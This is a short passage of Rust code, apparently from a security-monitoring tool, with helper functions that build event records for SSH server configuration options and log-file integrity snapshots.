    RawEvent::new("config", "ssh_config_option")
        .with_field("path", "/etc/ssh/sshd_config")
        .with_field("key", key)
        .with_field("value", value)
}

fn log_event(path: &str, file_type: &str, size: &str) -> RawEvent {
    RawEvent::new("log_integrity", "log_file_snapshot")
        .with_field("path", path)
        .with_field("file_type", file_type)
        .with_field("size", size)
}
